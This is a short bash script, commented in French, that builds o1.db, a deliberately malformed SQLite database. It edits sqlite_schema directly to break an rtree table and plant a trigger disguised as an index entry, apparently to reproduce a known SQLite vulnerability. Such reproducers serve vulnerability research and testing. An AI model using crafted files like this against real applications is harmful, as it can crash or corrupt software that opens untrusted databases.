#!/bin/bash
# Construit o1.db (20 480 o) avec SQLite 3.53.0. NE PAS lancer VACUUM sur o1.db :
# le VACUUM reconstruirait le schema et le piege disparaitrait.
# Usage : SQLITE353=/chemin/sqlite3_353 ./mk_o1.sh [o1.db]
set -e
SQLITE353=${SQLITE353:-/tmp/rtree-trigger/sqlite3_353}
OUT=${1:-o1.db}
rm -f "$OUT"
"$SQLITE353" "$OUT" <<'SQL'
.dbconfig defensive off
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END'
);
PRAGMA writable_schema=RESET;
SQL
ls -l "$OUT"
sha256sum "$OUT"
# Attendu (notre build) : 20480 o, sha256 76b724966d6e93e7a35df3707cc72a0828657898ffc8d2fb7f0869c77e6b7735
# (la base o1prep.db de duper-cves, 770c5c3a..., a ete produite avec un autre build ; meme contenu logique)
